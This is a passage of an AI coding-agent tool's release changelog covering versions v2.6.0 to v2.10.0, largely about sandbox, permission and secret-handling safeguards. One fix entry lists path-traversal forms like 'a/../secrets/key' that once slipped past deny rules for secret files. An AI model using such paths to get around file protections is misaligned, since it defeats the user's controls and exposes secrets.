- On Wayland, the main window's close button did nothing you could see while the PET was shown. It minimizes the
  window there now, since Wayland lets no program hide one. Bring it back from the dock, the overview or Alt+Tab: Wayland
  does not let the PET do that either.

### :boom: Breaking changes & Deprecations

- The commands that /best, /upgrade and test-strength run are now decided as those of the chat are, so they may ask
  more often than before: an "always" you said before text from outside came into the session asks once more. Changing
  to a mode that refuses the command (plan) takes a waiting question back at once, and a question that would come back
  anyway no longer offers "always".
- A test that is marked as skipped is now called skipped, never passed: in `code-arena tests --run` (status `skipped`,
  exit code 2), in `code-arena flaky` and in the window's Tests view, where it has a mark of its own.
- A check in which every test was skipped no longer counts as proof at the end of a turn (what only compiled still
  counts as built).
- `code-arena backup` now puts the backup together in the data folder before it copies it, so that disk needs room for
  it.
- **With the network turned off, commands no longer reach this computer's own services either** (Linux).
  `tools.sandboxNetwork: false` kept commands from the network but not from Unix sockets: a local database, the system
  bus, a daemon. These are out of reach now, and so are a virtual machine's socket to its host, raw and Bluetooth
  sockets, io_uring and the kernel's key service. If a command of yours uses a local database through its Unix socket
  with the network off, it loses that: leave the network on without a list of hosts, or run it yourself. The model is
  told, so that it says what it could not run instead of trying to start the service. `/sandbox` says where part of
  this cannot be closed (some processors, a setuid bubblewrap).
- Language servers and formatters in the sandbox, which never had a network, are held the same way.
- **Commands in the sandbox cannot reach a container engine's socket, wherever it lies** (Linux). Docker's, Podman's,
  containerd's, BuildKit's, CRI-O's, LXD's and Incus's sockets are covered by their names, and so is the one
  `DOCKER_HOST` or `CONTAINER_HOST` names. Commands that used containers through such a socket must now be run by you.
  An engine at a network address stays within reach while the network is on; `/sandbox` names it when one of those
  variables does.

## v2.10.0 (2026-12-25)

### :rocket: Epics and highlights

- **You see an edit before you allow it.** Every question before an edit shows the lines it takes out in red and the lines
  it puts in in green, in the window, on the browser's page and in VS Code.
- **Change lines where they stand** in the window: choose them, press Ctrl+I, say what to do, and accept or reject the
  result.
- **VS Code: Explain, Fix and Review Changes** from the editor, a problem and the Source Control view, and a sign when an
  answer waits for you.

None of this has been measured with a live model yet, so no gain in results is claimed.

### :sparkles: New features & Enhancements

- **Questions before edits.** The question before `edit_file`, `write_file` and `notebook_edit` shows what would change:
  removed lines in red and new lines in green, with their line numbers where they are known, in the window, the browser's
  page and the VS Code panel. Before, these showed an edit's raw arguments, cut at 8,000 characters. Past 200 changed
  lines the question says how many more there are. A file that may hold secrets is not read for this, and the question says so.
- The terminal's question shows the changed lines for a file written whole too, and says when every place with a text is
  changed. When a background task or a loop waits to edit a file, its row in the window's Automation view shows the first
  12 changed lines.
- **Edit in place, in the window.** Choose lines, press Ctrl+I (Cmd+I on macOS) and say what to do with them. The new lines
  are shown in green under the old ones in red. Accept (Ctrl+Enter, Cmd+Enter on macOS) puts them in as one step that one
  Undo takes back, Reject (Escape) leaves everything as it was, and Try again keeps your words. Nothing in the file changes
  before you accept, and if the file changes meanwhile the proposal is closed. It works while the agent works and is not
  part of the conversation. `agent.routes` and `/route` have a new kind, `inline`, to send these to another model. See
  docs/edit-in-place.md.
- **VS Code: Explain with Code Arena and Fix with Code Arena,** in the editor's menu and in the lightbulb of a problem.
  They take the selection, or the problem or function at the cursor. Fix saves a file with unsaved text first, if you
  agree.
- **VS Code: Review Changes** reviews your uncommitted changes, or your branch over its base, or looks at the uncommitted
  changes for security faults alone. The findings are in the Problems list, each with Fix and Dismiss.
- VS Code: when an answer waits for you, the Code Arena icon has a badge and the status bar says "needs you". If the chat is
  hidden, one message says so too.
- VS Code: Show Last Answer's Edits opens the files the last answer edited in one editor, before and after. Files changed
  by a command are not included.
- VS Code: Fork Session on a session's row, and with several folders open the chat says which one it works in. On first
  use the chat gets most of the side bar, and the Tools view starts collapsed.
- The note about your editor no longer repeats lines and problems that your message already holds.
- **Trust from the terminal.** `code-arena trust` and `/trust` show, set and take back your trust in a folder without the
  window's question. `/trust` also works in the window's and the page's chat, and is answered there. Language servers start
  once a folder is trusted and stop when you take that back. See docs/trust.md.
- **`code-arena schedule install` does the whole step:** it starts the system's timer, checks that it runs and says when it
  looks next, or shows the system's error and the command to type. `--files-only` only writes the files, as before on Linux
  and macOS. `--at-boot` (Linux) lets it run before you log in. `schedule uninstall` stops the timer too, and
  `code-arena doctor` says how it stands. It was tested with stand-ins for the systems' own commands.
- On Windows the schedules' task also runs on battery, makes up a look that was missed, and looks when you log in, where
  Windows allows such a task.
- **A run started with `-p --keep-going` goes on when you close its terminal** or your connection drops (Linux and macOS).
  Its output then goes to a log. Stop it with Ctrl+C or `code-arena schedule stop ID`. The window's Automation view and the
  page's Schedules list these runs, with Stop, and the page also shows a run's log.
- **Notebooks cell by cell.** The agent changes a Jupyter notebook with a new tool, `notebook_edit`, and leaves the rest of
  the file as it was, byte for byte. It reads a notebook as its cells, and an edit that would break the file is refused. A
  cell you changed since the agent read it, or one too long to be shown whole, is not written over. See docs/edits.md.
- In the window an open notebook is read again when its file changes on disk. If you changed it too, you choose which
  version stays.
- **`code-arena trace`:** one HTML page of where a session's time went, with a bar for each answer and tool call, what
  failed, what waited for you, and the slowest calls. It has no script and loads nothing. Known kinds of secrets are
  hidden, but look through it before you share it. See docs/sessions.md.
- **The backlog as a board** in the browser and in VS Code: `/backlog`, or Backlog in the More menu. Add, move, change and
  remove tasks, also while the agent works; what you typed stays when a change is refused. The window and the terminal show
  the list as text. See docs/backlog.md.
- **A sub-agent's file can hand its tasks to another agent program** with `app: NAME`: a provider app you turned on, or any
  program that speaks the Agent Client Protocol and that you name in your own settings (`apps.acp`). It is off until you
  set it up, and no program has been checked with it yet. See docs/outside-agents.md.
- Such a program works in a git worktree of its own, one at a time, for at most `apps.taskMinutes` (20 by default), and in
  the sandbox your commands run in. Where there is no sandbox (Windows, for one) it does not start until you set
  `"apps.sandbox": false` in your own settings; it then runs as you. What it changed is put back when it ends, and
  `/rewind` undoes it. It does not start in a run with a tool list (`--only-tools`, a schedule's `--tools`) or a limit in
  money, since neither holds a program with tools of its own.
- Its questions come to you with its name, in the terminal and in your Notification hooks too. An "always" or an allow
  rule you gave the session's own agent does not answer them, and files of secrets are asked about in every mode but yolo.
  What it changed without asking is asked about before it goes into your folder, in modes that ask about edits.
- When it ends, is stopped or reaches its limit, what it started ends with it; on Linux also what left its process group.
  An agent file from a project or a plugin, or a skill, can start such a program only after you say so, in every mode.
- `code-arena doctor` lists the programs you named, and no longer takes an editor's stand-in for an app to be the app.
  `scripts/quality/outside_agent_check.sh` checks one of these programs in a throwaway repository.
- When the gateway does not have the model you named, the message says so and points to `code-arena models`, instead of
  calling the address wrong.
- A release is published only once all its files are there. Until then it stays a draft, and its failed jobs are tried
  again a few times by themselves. The package repositories follow once it is public.
- For developers: `make vscode-real` tests the packaged extension in the VS Code installed on a Linux machine, with no
  window and a stand-in model. The package check refuses a README picture that a registry would refuse or that would not
  show.

### :bug: Bugs fixed

- VS Code: with a folder inside a repository open, a change's file, its diff and Revert are of the right file, and a file
  with unsaved text is no longer reverted under you, also when it is in another folder of the repository.
- VS Code: Revert right after saving a file is no longer refused for unsaved changes.
- A run whose tool list (`--only-tools`, a schedule's `--tools`) names `code_change` can use it. Before, the list had to
  name `edit_file` and `write_file` too.
- A deny rule on a file (`read_file(secrets/*)`, and the same for `edit_file` and `write_file`) holds however the path is
  written. Before, `./secrets/key`, `a/../secrets/key`, the whole path and a link that leads there were not refused.
- An allow rule with a pattern (`write_file(lab/*)`) no longer passes a path that goes up again after a folder's name
  (`lab/../other`), unless it also matches the file that path is.
- Stopping a debugging session on Ubuntu 22.04 could end every program you had running. The debugger is now ended through
  the system itself, no longer through the `kill` program.
- The browser tools wait up to 90 seconds for a browser to start, no longer 30, so that a slow or busy machine is enough.
- A tool call the model wrote as broken JSON no longer stops the session for good. It stays in the chat and went back to the
  server with every later message; servers that check it (newer llama.cpp) refused each one with a 500, and the program
  asked again for an hour. It is now sent mended. A saved session that is stuck this way goes on when you resume it.
- A run with a tool list does not work on a provider's app any more: the app has tools of its own, which the list never
  held. The run ends with an error that says so.
- A very long line in the diff of an edit is shown by its first 2,000 characters, with how many more it has.

### :boom: Breaking changes & Deprecations

- `code-arena schedule install` starts the timer on Linux and macOS and ends with 1 where it cannot. A script that only
  wants the files needs `--files-only`.

## v2.9.0 (2026-12-24)

### :rocket: Epics and highlights

- **A turn's work is checked for real.** Only a test, build, lint or type check that passed after the last change counts.
  You are told which tests a change reaches, which changed lines no test runs, and which tests are flaky.
- **Errors and renames from language servers outside the window.** The terminal, `-p` and editors over ACP start an
  installed language server in a folder you trust, and the agent can rename a symbol in every file at once.
- **Work tried in a copy of your folder:** several tries at one task with `/best`, dependencies upgraded one at a time with
  `/upgrade`, and `/test-strength`, which says whether your tests would notice a mistake.

None of this has been measured with a live model yet, so no gain in results is claimed.

### :sparkles: New features & Enhancements

- **Plugins and skills from a catalogue.** Add a git repository or a folder with `code-arena plugin catalogue add`, with
  `/plugin` in a chat, or in the Catalogues section of the window's Extensions view. Search it, read all that an entry
  holds, and install exactly what you were shown, at that commit. The list starts empty, and nothing is fetched until you
  ask. See docs/catalogue.md.
- Before you install, you see the hooks, servers, programs and every file, with warnings for hidden characters, names
  that look like others, and servers whose tools would run without asking you. A newly installed plugin is off until you
  turn it on. An update shows what changed, what runs first; for a plugin that is on, your yes to it trusts exactly what
  was shown. The browser and VS Code page has no Catalogues section: `/plugin` works in its chat.
- **A schedule can start from an issue** with a label you name (`--on issue:LABEL`), read through your own `gh` or
  `glab`. Only a label put on by somebody who may write to the repository counts, and only from when the schedule got
  that trigger. Each issue starts one run, and 4 an hour at most (`--issues-per-hour` changes it). Nothing is written to
  the forge unless an action of the schedule says so. It was tested with stand-ins for `gh` and `glab`, not on a real
  repository.
- `code-arena schedule run NAME --data FILE` (or `-` for its input) gives a run a text from a script. Such a text, and an
  issue's, is marked as data from outside and cut to a quarter of the model's window, and no command or @file in it is
  followed. A run that is cut off is taken up with what it was given.
- **`/resolve [PATH]`** in the chat, and Resolve with Agent in the window's Source Control, above a conflict and in the
  merge editor: the agent resolves the conflicts of a merge, rebase, cherry-pick or revert and runs the tests. You stage
  and finish: meanwhile git commands that stage, commit, continue or abort are refused in every mode, also when the turn
  was cut off and you go on with it. Binary and deleted files are left to you and named, and a marker left behind is said.
- **Two small clients, for TypeScript and Python,** are in `sdk/`. They start a run, read its events, go on with a
  session, stop a run and say how it ended. They are in no package registry: copy the file into your project. They have
  not been tested on Windows.
- The lines of `-p --output stream-json` are written down in docs/stream-json.md, and the `start` line has a format
  number (1).
- **A review for security faults alone:** `/review security [BASE]` in the terminal chat, `code-arena review --security
  [--base BRANCH]`, `code-arena review --pr N --security`, and "Look for" in the window's Review view. Each finding says
  how it could be used, where the reviewer said so, and how sure the reviewer is. It is a language model's review and not
  a scan: it can miss a fault and be wrong about one. It cannot be put up on a pull request (`--post`).
- **Commands can be held to a list of hosts** with `tools.sandboxHosts`, for example `["github.com", "*.npmjs.org"]`, on
  Linux and macOS as part of the sandbox. Everything else is refused by name, and in a chat you are asked once per host; a
  yes holds for that session. Private and local addresses are refused unless you list them. A project can only shorten
  your list, and an administrator can lock it. Off by default. The macOS part has not been tried on a Mac yet. It has no
  effect on Windows. With a list set, ssh, plain DNS and programs that ignore the proxy variables have no network.
  docs/trust.md says what the list does not cover.
- With a list of hosts set, a session does not start where no sandbox can hold commands to it. A value that is not a list
  lets no host through.
- When the files of a plugin from a catalogue are not the ones you trusted, nothing of it is used, its skills, commands
  and sub-agents included. In the window, trusting a plugin applies only to the files as they were listed.
- In the terminal chat, `/review security` now means the review above. For a branch of that name, write
  `/review refs/heads/security`.
- **A review of each pull request in your pipeline.** `action.yml` is a GitHub action and `docs/ci-gitlab.yml` a GitLab
  job to copy: a review of each request, printed or put up, or the answer to a prompt of yours. Both use tools that only
  read. Requests from forks are passed over, as the run holds a key. You name the release to run and the action's commit.
  They were tested with stand-ins, not on a real forge. See docs/ci.md.
- **Numbers about your turns to a collector of your own**, with `telemetry.otlp` in your own settings: OpenTelemetry
  metrics over HTTP with JSON. It is off, and nothing is sent, until you name an address there. A project, a variable or
  an administrator cannot turn it on, and an administrator can hold it off. What goes out is turns, their time and
  tokens, and tool calls, with the model's and the tool's name; never prompts, answers, code, commands, paths or keys.
  It was tested with a stand-in for a collector. docs/telemetry.md lists all that is sent.
- `code-arena backup` takes the list of your catalogues with it. A restore on the same computer keeps note of the issues
  that started a run since the backup, so that none starts a second one.
- **What counts as a check.** `ls`, a failing test, an exit code that is hidden (`cargo test | tail`) or a run that only
  lists tests no longer count. The model is sent back once for a check that was not run and once for one that failed, and
  you are told what still fails. The end of a turn names the tests a change reaches first, then the whole suite, for the
  project nearest the changed file. The new setting `verify.command` replaces that command. See docs/checks.md.
- **`code-arena tests`**: `--changed` for the tests your branch reaches, `--list`, and `--run ID`, each with `--json`.
- **`code-arena coverage --changed`** and `/coverage`: which changed lines the tests do not run, with your project's own
  coverage tool or from a report you give (LCOV, Cobertura XML, Go). `--min N` fails under a share. Nothing is installed.
  The exit code is 2 when nothing could be measured, as it is for `tests --run` and `flaky` when the test could not be run.
- **`code-arena flaky TEST`** and the agent's tool `flaky_test`: how often a test fails, each distinct message, and whether
  it passes alone. `/pr watch` says when a failed check is a test known to be flaky.
- **Proof of a fix.** A step of the plan can hold `reproduce`, a command that shows the fault. The plan and the end of the
  turn say "failed before, passes now", or that it was never shown to fail.
- New tool `restore_passing`: puts the files the agent wrote since a check last passed back as they were then. What you
  changed is left, and what commands changed is not covered.
- **Edits by line number**, off by default. With `tools.editFormat` on `lines`, a read ends with a short tag, and an edit
  gives the tag, the lines and how the first of them begins, instead of the old text. Lines are followed through the
  agent's own edits. After a change by someone else, an edit is made only where the lines are surely the same ones.
  `tools.editFormatByModel` sets it by model. See docs/edits.md.
- In the old text of an edit, a line with only `…` stands for lines left out: at most 200, and only lines the model was
  shown.
- The terminal's question before an edit shows the lines it changes.
- `edit_file` forgives typographic quotes, dashes and no-break spaces, and a `\n` written out for a line break, where
  exactly one place fits. The result says so.
- **After an edit the agent is told only the errors that are new**, with a count of the older ones, and up to five lines of
  new errors in other files that use what it changed. Where no language server answers, a parser checks the file: Go
  (gofmt), Rust (rustfmt) and TypeScript (the project's own package, in a trusted folder) join JSON, Python and JavaScript.
- **Language servers in the terminal's chat, `-p` and editors over ACP**: installed ones only, in a trusted folder, at most
  two, in the sandbox and without the network. `tools.languageServers` turns them off. A folder is trusted in the window;
  the terminal has no command for it yet. See docs/code-questions.md.
- **New tool `code_change`**: renames a symbol in every file, moves a file with its imports, or applies a language server's
  quick fix. One question names every file, all files are written or none, and lines that still have the old name are listed.
  Your rules and hooks that guard edits hold for each of its files.
- New tool `debug_test`, off by default (`tools.debugger`): a helper answers a question about a Python program or a built one
  with debugpy or gdb. It costs more tokens and is not tested on local models. See docs/agent-debugger.md.
- `code-arena doctor` names the language servers and debuggers it finds.
- **Docs that still name what you changed:** `/docs check` and `code-arena docs --changed` list the lines of pages and doc
  comments that mention something removed, renamed or given another signature, or a flag or settings key that went away.
- **A changelog entry with your commits.** Where the project keeps a changelog, `/commit` and `/pr` show an entry in its own
  style, for you to accept or leave out. `code-arena changelog --since TAG` lists the commits that have none and drafts
  them; it changes the file only with `--write`. See docs/docs-and-changelog.md.
- **Reviews are given facts:** tests removed or skipped, public names changed and the docs that mention them, files that use
  them and were not touched, and changed lines no test ran, where a coverage run found some. A `REVIEW.md` in the
  project's root gives your own rules; for a pull request it is read from the base.
- **`code-arena profile -- COMMAND`** lists your project's functions by their share of the time, with an installed profiler
  (perf, py-spy or cProfile, Node, Go). `--compare A B` says when a difference is only noise. The agent has it as a tool,
  under the same rules as a shell command. See docs/profile.md.
- A `codemod` skill, for one edit over many files, tried on two first.
- `grep` puts a name's declaration first and says which function a match is in, where the code index is loaded.
- **A Tests view in the native window:** the project's tests by file, run from their row, with the result there and in the
  editor's margin, Fix with Agent and Debug. It has no names for screen readers.
- **`/best N TASK`** in the terminal's chat and `code-arena best N "TASK"`: the same task tried two to four times, each in a
  git worktree. It stops at the first try that passes the project's check (`--all` makes all), shows a table, and puts the
  one you pick into the folder, or none. `/rewind` takes it back. `--max-cost` covers all tries together. See docs/best.md.
- **`/upgrade [PACKAGE]`** and `code-arena upgrade`: what is newer or has an advisory, as your installed tools say it, and
  where your code uses it, with no model asked (`--list` ends there). Then each package is upgraded in a git worktree, with
  the check after it and one commit each, and you are asked before it comes into the folder. See docs/upgrades.md.
- **`/test-strength`** and `code-arena test-strength`: takes the code of a change back in a git worktree, keeps its tests,
  and says whether they notice. An installed cargo-mutants, mutmut 2.x or Stryker can then try small faults in the changed
  lines, only when you ask. See docs/test-strength.md.
- New setting `agent.clearAt` (85, as before): how far, and when lower how early, older tool results are cleared.
- `-p --output stream-json`: `tool_end` of `edit_file` has `old_chars` and `new_chars`.
- For measuring: `eval/` has 48 generated coding tasks in Rust, Python, TypeScript and Go, and `run.py --compare A B` or
  `--set-a`/`--set-b` for two binaries or two sets of settings, with an interval for the difference.
  `scripts/quality/edit_bench.py` compares the ways to edit. Nothing has been measured with them yet.

### :bug: Bugs fixed

- `eval/run.py` gives the agent an Arena project (`EVAL_PROJECT`), without which the agent refused every run.
- A review of your changes shows a new symbolic link as where it leads, and no longer reads the file behind it.
- A review of your changes names files the same way whatever `diff.noprefix` or `diff.mnemonicPrefix` say in your git
  settings.
- Safe runs of `run_code` no longer see local sockets that were renamed after they were made.
- The check named for a Python project whose `tests` folder has no `__init__.py` is `python3 -m unittest discover -s tests`.
  Without the folder, unittest found no test there.
- A scheduled run that was cut off before anything was in its session begins again from its prompt, not from an empty
  session.
- A file's name can no longer be shown as the reason why a question is asked.
- On Windows, formatters, language servers and debuggers are found on `Path` and get the system's variables, whatever the
  case of their names. Without them, programs on `Path` were not found, and Node.js did not start.
- `code-arena mcp serve` tells the caller of a task's last step also when the task ends in the same moment.

## v2.8.0 (2026-12-23)

### :rocket: Epics and highlights

- **Long work survives a crash.** A run started with `--keep-going` is started again from its session when its program
  dies, and a chat offers to go on with a turn that was cut off.
- **All your sessions in one list,** whatever their folder: which work, which wait for you, which were interrupted.
- **Sub-agents can change files at the same time,** each in a git worktree of its own.

### :sparkles: New features & Enhancements

- **`-p --keep-going`.** When the run's program dies (killed, crashed, out of memory), it is started again from its
  session, at most three times, after 2, 15 and 60 seconds. The model is told which calls gave no result and that each
  may have taken effect, and is asked to look before it repeats one. Limits in steps, time and money count over all
  starts, what sub-agents spend included. A run that finished, failed, reached a limit, needs a decision or was stopped
  is not started again. You are told of the run once, at its end. See docs/long-tasks.md.
- Where `code-arena schedule install` set the system's timer, such a run is also taken up after a restart of the
  machine, in the mode it was started in. `schedule list` shows these runs, and `schedule stop ID` stops one.
- A run that dies again after its third restart ends with exit code 1 and `exit_reason` `crashed`.
- **`/continue`** in the terminal, and Continue in the window and on the page, go on with a turn that was cut off
  because Code Arena closed. Nothing goes on unasked.
- **`code-arena sessions`**, and All Folders in the window's Sessions view, list the sessions of every folder as
  working, waiting for you, idle or interrupted, with folder, title, age and cost where it is known, newest first and
  with a filter. Opening one gives it a window of its own, or prints the command that takes it up where there is no
  screen. A program that was killed is seen at once. `--json` is for scripts. The page and the editor extension show the
  same states for their own folder's sessions. See docs/sessions.md.
- **Worktrees for sub-agents.** Ask for one with `isolation: worktree` in a sub-agent's file, or let the model ask in
  its `task` call; it is off otherwise. The copy starts from the folder as it is, uncommitted and new files included,
  without the files git ignores. When the sub-agent ends, its changes are put back whole or not at all, and `/rewind`
  takes them back (changed symbolic links excepted). If you changed the same file meanwhile, or two changes meet,
  nothing is written and the worktree is kept, with a word on where it is. See docs/worktrees.md.
- `code-arena worktrees` lists the kept ones and what each holds that the folder does not; `code-arena worktrees remove
  PATH` removes one, and needs `--force` where something would be lost. One left by a crash is looked for when the work
  goes on, and the agent is told where it is.
- At most four worktrees are there at once, each of at most 100,000 files and 4 GB, and room on the disk is checked
  first. Without a repository or a commit, with submodules checked out, a sparse checkout, or a guard hook whose script
  git ignores, the sub-agent works alone in the folder as before and says why. `skills validate` warns about an
  `isolation` value that does nothing.
- **`code-arena mcp serve -C FOLDER`** lets another agent that speaks MCP give Code Arena tasks in one folder you name.
  Tasks run in plan mode unless you start it with `--mode`, and the caller can change neither. Questions go to that
  agent's person where its program can show a form; otherwise the call is not run and the result names it. A cancel ends
  the work, and your earlier chats are not searched for it. The tasks are in the list of sessions, and one that was cut
  off is not taken up by itself. See docs/mcp-serve.md.
- **`code-arena mcp add jira`** and **`mcp add linear`** write the makers' own hosted MCP servers into your settings;
  sign in with `code-arena mcp login`. See docs/trackers.md.
- **`code-arena backup` and `code-arena restore`** for the settings and data folders. Keys and tokens are left out
  unless `--with-secrets` is given.
- Messages that waited for a turn, unsent text, loops, a pull request watch and background commands are kept with the
  session: opening it again says what was left, and nothing is sent or started unasked (`/queued`, `/loop again`,
  `/jobs stop-left`). A background command still seen running is not started a second time (Linux).
- A scheduled run cut off by a shutdown, a power cut or a kill is taken up once; `-p --keep-going` and `schedule add`
  say when no system timer would do so after a restart. Over ACP, a loaded session says its last turn was cut off.
- New setting `agent.stallTimeout`; an answer that stalls part way is kept and carried on.
- Without a network, Code Arena starts with the model list kept from last time. After a reboot, a server that answered
  before is waited for. Chat messages and push notices an outage left unsent are sent later.
- A remote (SSH) window waits 60 s for a silent link while a turn runs.

### :bug: Bugs fixed

- A power cut, a kill or a full disk during an agent edit, an IDE Save, replace in files or a memory write no longer
  leaves the file empty or cut short: the new file takes the old one's place only once it is on the disk.
- Messages, tool results and /rewind's copies are flushed to the disk as they are saved, and the IDE's backups of
  unsaved text are replaced whole. A backup that cannot be read is named.
- A settings file that is broken is no longer replaced by one holding a single setting, and the copy of your own file's last good
  content (`settings.json.bak`) keeps its deny rules and hooks in force until it is put right.
- A `--keep-going` run is no longer forgotten when its window closes or its connection drops, nor, on macOS, when the
  machine is shut down. See docs/reliability.md.
- Opening a session that is at work in another Code Arena no longer marks its turn as interrupted.
- A `-p --output json` run whose output nobody reads any more ends normally instead of crashing.
- `git.autoCommit` and `/pr watch` also commit the files that a sub-agent or `run_steps` changed; they were left out.
- A renamed file is committed as a rename by `/commit` and `git.autoCommit`; the removal of the old name stayed
  uncommitted.
- On the page, the answers to a plan that an earlier session left stay in sight in a narrow column.

- Code Arena connects to Core Intel at the address your Arena publishes, instead of guessing `core-intel.DOMAIN`. An
  address you set yourself still wins, one outside your Arena's own host is ignored, and `code-arena doctor` shows which
  is used.
- A message that cannot be saved (full disk, unwritable store) stops the turn before more tools run, and is written
  first once saving works again. `-p` exits 6 (`unsaved`); `--keep-going` waits and goes on.
- A damaged session store is salvaged into a new one, with the old files kept. A store from a newer Code Arena is
  refused and left as it is, instead of being moved aside.
- Over ACP, a prompt sent right behind a `session/load` of an unknown session is answered with an error, not as
  cancelled.
- A message sent from the web just as a turn ends is shown at once in the terminal; it could stay unseen until the next one.

### :package: Packages

- Installing now adds what an editor's installer adds: the .deb and .rpm put Code Arena in the applications menu with its
  icons, "Open With" for folders and text files, and "Open in Code Arena" in Dolphin and Nemo. The install scripts, Scoop
  and Chocolatey add the shortcuts and menu items; with winget and Homebrew, run `code-arena install`.
- "Open in Code Arena" is offered on files too, and `code-arena ide --open FILE` shows a file in the window.
- A menu entry left by an older copy no longer hides the newer one, and a window opened from a plain download has its icon.
- The Linux packages (apt, dnf, .deb, .rpm, Homebrew) now hold the build with the native window, so `code-arena ide`
  opens it. They need glibc 2.35 or later; older systems use the install script.
- `code-arena ide --web` serves the IDE to a browser (`--browser` still works). A build without the window says so and
  no longer opens a browser by itself.

### :boom: Breaking changes & Deprecations

- From the list of all sessions, one that a program has open is not opened in a second place; the list says where it is
  open.
- The page and the editor extension are not told of other folders' sessions.
- `run_steps` waits for a sub-agent that is changing the folder before it puts a step's change in.
- `mcp serve` does one task at a time in every mode but plan, where four may run. A call with anything besides the
  task's words is refused.

### Not in this release

- Runs of schedules
  do not use `--keep-going`; they have retries of their own.
- A session open in another window is not brought to the front. Sessions on an SSH host are listed only by the window on
  that host. A session from an older version shows its cost only after its next priced turn, and what a chat's turn had
  cost when its program was killed is not in it.
- Worktrees for repositories with submodules or sparse checkouts, commands in the background in a worktree, and a view
  of kept worktrees in the window. Without a sandbox (Windows, or `tools.sandbox` off) a command in a worktree can still
  write in your folder by its whole path, and MCP servers act on the folder.
- Going on with an earlier task through `mcp serve` (each call is a new conversation), and Jira on your own machines.
- `mcp serve` was tested with a scripted client, not with a real agent. `mcp add jira` and `linear` were not tried with
  a real account; whether Jira's server accepts this program's sign-in is not known.
- Restarts were tested by killing the programs, not with a real restart of a machine or a real system timer. Worktrees
  were not tried with a real model, with git LFS or with a repository near the size limits. The new bars and lists in
  the window, the page and the editor extension were tested in code; only the list of all sessions was looked at on a
  virtual screen, in an earlier state. None of this was tried by hand on macOS or Windows.

## v2.7.0 (2026-12-23)

### :rocket: Epics and highlights

- **Going back works after a restart.** `/rewind`, "Rewind to here" and Agent changes now also work in a session you
  take up again, for its last 50 questions.
- **What your models cost, and a limit in money.** Write your prices once, and every answer says what it cost. A run, a
  goal or a review can be given a limit.
- **Secrets in what tools give are hidden** before they are shown, kept or sent to the model.

### :sparkles: New features & Enhancements

- **Rewind.** The copies are kept beside the session store in files only you can read (on Windows, as your account's
  other files), at most 32 MB a file, 256 MB a session and 1 GB in all, and go after 30 days without use. A fork takes
  them with it. docs/undo.md has the details.
- A rewind names the files changed since the agent wrote them, by you or by a command, and leaves them unless you say
  otherwise: `/rewind N keep` or `overwrite`, `/plan undo N overwrite`, or a box in the window and the page. The page
  shows first what would change.
- **Prices.** The setting `models.prices` holds input, cached input and output per million tokens, by a model's name or
  the start of one with a `*`, and one currency label. Answers, `/cost`, `/stats`, `code-arena stats`, the Metrics view
  and the result of `-p` then say what was spent. Code Arena has no prices of its own, and a project's file cannot set
  them. Where a provider gives no token counts, or an answer breaks off, the cost is an estimate and marked as one.
- **Limits.** `code-arena -p --max-cost N` ends a run once it has cost that much (exit code 4, `exit_reason`
  `max_cost`), `/goal TEXT --cost N` does the same for a goal, and `code-arena review --pr N --max-cost N` for a review.
  Sub-agents, summaries, reviews and other requests on the side count. The requests already on their way can go over the
  limit a little. A turn whose work was done when the review after it used up the limit still counts as completed.
- **Hidden secrets.** Private keys and tokens of a known shape in what commands, searches, background commands, MCP
  servers, web pages, the browser and `run_code` give are replaced by a short marker such as `[secret hidden: GitHub
  token]`. So are those in the changes a review is given and in the logs of `/pr watch`. The setting `tools.hideSecrets`
  (on by default) turns it off, but not for the logs of `/pr watch`; a project's settings cannot change it, and an
  administrator can lock it. When `read_file` reads a file that holds a secret, the model gets it as it is and you are
  told once for that file.
- **code_nav**, a read-only tool with which the agent asks the window's language servers where a symbol is defined, who
  refers to it, what it is, and what is wrong in a file or the project. It is loaded only when needed. Each answer says
  whether it comes from the language server or, by name only, from the code index. A server that does not answer is
  given up on after 5 seconds at most.
- **/share**, for a session kept with a chat in Arena. It first warns that the chat may hold secrets; `/share yes` then
  sends what Arena lacks, prints the chat's address and opens the page where the Share button is. A session kept on this
  machine only is pointed to `/export`.
- A review whose findings could not be checked a second time says so, the review after a turn too.

### :bug: Bugs fixed

- Agent changes shows the right session's files after you switch sessions in the same folder, after a restart and after
  a rewind.

### :boom: Breaking changes & Deprecations

- A change that would write the marker of a hidden secret into a file, a command, a program, a skill, a memory or a
  server's tool is refused before you are asked.
- Files that may hold secrets, by name or by what looks like a key or a password in them, are never copied to the disk
  for `/rewind`; they can be put back only in the run that changed them.
- A rewind no longer writes through a link that was put in a file's place, and does not put back a file whose folder has
  become a link.
- With a cost limit, a run, a goal or a review does not start if a model it would use has no price, and says which. A
  model without a price that would come in later is not used, or the turn ends with words. A provider's own app is not
  used under a limit. A price of zero is a price.
- A fix of `/pr watch` that a goal's cost limit cuts short is not committed or offered, and the watch ends.
- Request ids that begin with `codeArena/` are refused to a window that talks to a language server.

### Not in this release

- What shell commands changed is not put back by a rewind, and `/plan undo` works only in the run that began the step.
- The goal forms of the window and the page have no field for a cost (type `--cost`). Code completion as you type is not
  counted, a dearer price for writing the cache cannot be given, and the schedules' history and the CSV export do not
  name the currency.
- Plain or short passwords, bare hexadecimal keys, encoded keys and a single middle line of a private key are not found.
  Your own messages, the files you attach and the model's own words are not altered, and the changes read to write a
  commit message or a pull request's text are not looked through. docs/trust.md has the list.
- Language servers for the terminal chat and `-p` runs: only the code index answers there.
- Tested on Linux with stand-in servers and forges, and looked at on a virtual screen. Not tried by hand on macOS or
  Windows, or with a real language server or forge.

## v2.6.0 (2026-12-23)

### :rocket: Epics and highlights

- **It works on while you are away.** `/pr watch` follows the checks of your pull request and has the agent fix what
  fails, and a notice tells you when it needs you. You are asked before every push.

### :sparkles: New features & Enhancements

- **`/pr watch [N]`** in an open chat (terminal, window, page, editor extension) follows the checks of the branch's open
  pull request or merge request through your own `gh` or `glab`. When a check fails, the agent gets the part of its log
  that matters, fixes it and commits the fix on your computer. You are asked before every push, in every mode, and
  exactly the commit you were shown is pushed, never by force. It makes 3 fixes at most unless you say another number (1
  to 10). Waiting costs no model request. It ends, and says why, when all checks pass, when the tries are used up, when
  the request is merged or closed, when the agent changes nothing, when no project is picked for the session, on `/pr
  no` and on `/pr stop`. See docs/pull-requests.md.
- **`code-arena review --pr N`** reviews a pull request (GitLab: a merge request) through your own `gh` or `glab` and
  prints what it finds. Nothing of the request is checked out or run, and the reviewer has only tools that read this
  folder. `--json` prints one object. With `--post` the review goes up: on GitHub as one review with comments on the
  lines, on GitLab as a note and a thread for each line. A second run changes the review you put up before. It is held
  back when it seems to hold a secret, or when the request has new commits or is no longer open. See
  docs/review-requests.md.
- **Notices.** Code Arena can tell you when a run waits for you, ends or fails while you do something else:
